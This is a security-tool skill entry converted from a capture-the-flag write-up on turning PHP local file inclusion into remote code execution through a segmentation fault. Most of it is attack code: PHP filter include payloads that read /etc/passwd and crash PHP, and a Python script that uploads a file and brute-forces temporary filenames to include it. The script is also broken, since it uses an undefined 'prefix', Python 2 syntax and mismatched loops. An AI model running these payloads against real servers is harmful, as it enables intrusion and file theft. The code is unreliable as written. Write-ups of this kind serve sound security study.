---
id: challenge-lfi2rce-via-segmentation-fault-38e2e0
name: LFI2RCE via Segmentation Fault
description: Public write-up for LFI2RCE via Segmentation Fault.
category: web
triggers: [lfi2rce via segmentation fault, lfi, unknown, lfi2rce, segmentation, fault]
tools: [python, file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-3b0703f0df33
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# LFI2RCE via Segmentation Fault

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-3b0703f0df33.json` (`TECH-AF6C7CE47BCD2CFD`)
**Source validation:** `imported`

## When to use

- LFI2RCE via Segmentation Fault
- lfi
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
// PHP 7.0
include("php://filter/string.strip_tags/resource=/etc/passwd");

// PHP 7.2
include("php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAAAAAAAAAAAAAAAAAAAAA%ff%ff%ff%ff%ff%ff%ff%ffAAAAAAAAAAAAAAAAAAAAAAAA");
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```python
# upload file with segmentation fault
import requests
url = "http://localhost:8008/index.php?i=php://filter/string.strip_tags/resource=/etc/passwd"
files = {'file': open('la.php','rb')}
response = requests.post(url, files=files)

# Search for the file (improve this with threads)
import requests
import string
import threading

charset = string.ascii_letters + string.digits

host = "127.0.0.1"
port = 80
base_url = "http://%s:%d" % (host, port)

def bruteforce(charset):
    for i in charset:
        for j in charset:
            for k in charset:
                for l in charset:
                    for m in charset:
                        for n in charset:
                            filename = prefix + i + j + k
                            url = "%s/index.php?i=/tmp/php%s" % (base_url, filename)
                            print url
                            response = requests.get(url)
                            if 'spyd3r' in response.content:
                                print "[+] Include success!"
                                return True

def main():
    bruteforce(charset)

if __name__ == "__main__":
    main()
```

## Placeholders to review

`PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
